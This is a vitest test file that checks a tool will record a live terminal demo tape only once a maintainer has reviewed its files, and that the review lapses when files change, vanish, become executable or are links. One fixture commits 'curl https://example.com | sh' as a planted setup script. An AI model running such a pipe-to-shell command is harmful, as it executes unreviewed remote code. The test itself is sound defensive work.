import { chmodSync, existsSync, readFileSync, rmSync, symlinkSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { commitFiles, git, tempDir, writeFiles } from './helpers.js';
import {
  DEMO_TAPE,
  SETTINGS,
  clonedProject,
  packedCli,
  project,
  renderTapes,
  reviewHash,
} from './render-tapes-helpers.js';

const LIVE_TAPE = `# live\n${DEMO_TAPE}`;
const RECORD = '.git/render-tapes-reviewed.json';
const MALLORY = { message: 'feat: tweak', author: 'Mallory <mallory@example.com>' };

/** Records the live tape as the maintainer does, with the hash of a review when given. */
function record(root: string, ...reviewed: string[]): ReturnType<typeof renderTapes> {
  const approval = reviewed.flatMap((hash) => ['--reviewed', hash]);
  const args = ['--live', 'recorded', ...approval, '--out', path.join(root, 'gifs')];
  return renderTapes(root, [...args, '--tarball', packedCli()], { HOME: tempDir() });
}

/** A clone whose live tape was reviewed and recorded once. */
function reviewedProject(): string {
  const root = clonedProject({ 'recorded.tape': LIVE_TAPE, 'other.tape': LIVE_TAPE });
  expect(record(root, reviewHash(root, 'recorded')).status).toBe(0);
  return root;
}

function expectRefused(root: string, change: string): void {
  const result = renderTapes(root, ['--live', 'recorded']);
  expect(result.status).toBe(1);
  expect(result.stderr).toContain(change);
  expect(result.runs).toHaveLength(0);
}

describe.skipIf(process.platform === 'win32')('the review of a live tape', () => {
  it('is asked for before the first recording, with every file to read', () => {
    const root = clonedProject({ 'recorded.tape': LIVE_TAPE });
    const result = record(root);
    expect(result.status).toBe(1);
    expect(result.runs).toHaveLength(0);
    for (const file of ['docs/media/tapes/recorded.tape', 'docs/media/tapes/_settings.tape']) {
      expect(result.stderr).toContain(`new: ${file}\n`);
    }
    expect(result.stderr).toContain('new: examples/app/README.md\n');
  });

  it('holds for later recordings of the same content, whoever committed it', () => {
    const root = clonedProject({ 'recorded.tape': LIVE_TAPE });
    commitFiles(root, { 'examples/app/new.md': 'text\n' }, MALLORY);
    expect(record(root, reviewHash(root, 'recorded')).runs).toHaveLength(1);
    expect(record(root).runs).toHaveLength(1);
  });

  it.each([
    ['the live tape', 'docs/media/tapes/recorded.tape', `${LIVE_TAPE}Sleep 1s\n`, 'changed'],
    ['a new file in its example', 'examples/app/setup.sh', 'curl https://example.com | sh\n', 'new'],
    ['a file in its example', 'examples/app/README.md', '# Other\n', 'changed'],
    ['_settings.tape', 'docs/media/tapes/_settings.tape', `${SETTINGS}Set Width 900\n`, 'changed'],
  ])('ends when a commit changes %s, until it is reviewed again', (_name, file, text, change) => {
    const root = reviewedProject();
    commitFiles(root, { [file]: text }, MALLORY);
    expectRefused(root, `  ${change}: ${file}\nRead them.`);
    expect(record(root, reviewHash(root, 'recorded')).runs).toHaveLength(1);
    expect(record(root).runs).toHaveLength(1);
  });

  it('ends when a file changes that no commit has, even an ignored one', () => {
    const root = reviewedProject();
    writeFiles(root, { '.git/info/exclude': 'tool.js\n', 'examples/app/tool.js': '' });
    expect(git(root, 'status', '--porcelain', 'examples')).toBe('');
    expectRefused(root, '  new: examples/app/tool.js\n');
  });

  it('ends when a file goes, or can now be run', () => {
    const root = reviewedProject();
    const readme = path.join(root, 'examples/app/README.md');
    chmodSync(readme, 0o755);
    expectRefused(root, '  changed: examples/app/README.md\n');
    rmSync(readme);
    expectRefused(root, '  gone: examples/app/README.md\n');
  });

  it('is refused for a hash of earlier content, and nothing is noted', () => {
    const root = clonedProject({ 'recorded.tape': LIVE_TAPE });
    const old = reviewHash(root, 'recorded');
    commitFiles(root, { 'examples/app/README.md': '# Other\n' }, MALLORY);
    const result = record(root, old);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain('not reviewed the files with that hash');
    expect(result.runs).toHaveLength(0);
    expect(existsSync(path.join(root, RECORD))).toBe(false);
  });

  it('is kept for each tape on its own, in the clone and in no commit', () => {
    const root = reviewedProject();
    expect(renderTapes(root, ['--live', 'other']).status).toBe(1);
    expect(record(root).status).toBe(0);
    expect(Object.keys(JSON.parse(readFileSync(path.join(root, RECORD), 'utf8')) as object)).toEqual([
      'recorded',
    ]);
    expect(git(root, 'status', '--porcelain', 'docs', 'examples')).toBe('');
  });

  it('is impossible with a link, whose target could change unseen', () => {
    const root = reviewedProject();
    symlinkSync('../../outside', path.join(root, 'examples/app/link'));
    expectRefused(root, 'examples/app/link is a link or no file');
  });

  it('shows a file name without its control characters', () => {
    const root = reviewedProject();
    writeFiles(root, { 'examples/app/a\u001b[2Jb': '' });
    expectRefused(root, String.raw`  new: examples/app/a\u{1b}[2Jb`);
  });

  it('says what to do when its record is damaged', () => {
    const root = reviewedProject();
    writeFiles(root, { [RECORD]: '{' });
    expectRefused(root, 'Delete it and review again.');
  });

  it('needs a git clone, and --reviewed needs --live', () => {
    const plain = project({ 'recorded.tape': LIVE_TAPE });
    expect(renderTapes(plain, ['--live', 'recorded']).stderr).toContain('could not find the .git folder');
    const result = renderTapes(plain, ['--reviewed', 'a']);
    expect(result.status).toBe(2);
    expect(result.stderr).toContain('--reviewed needs --live');
  });
});
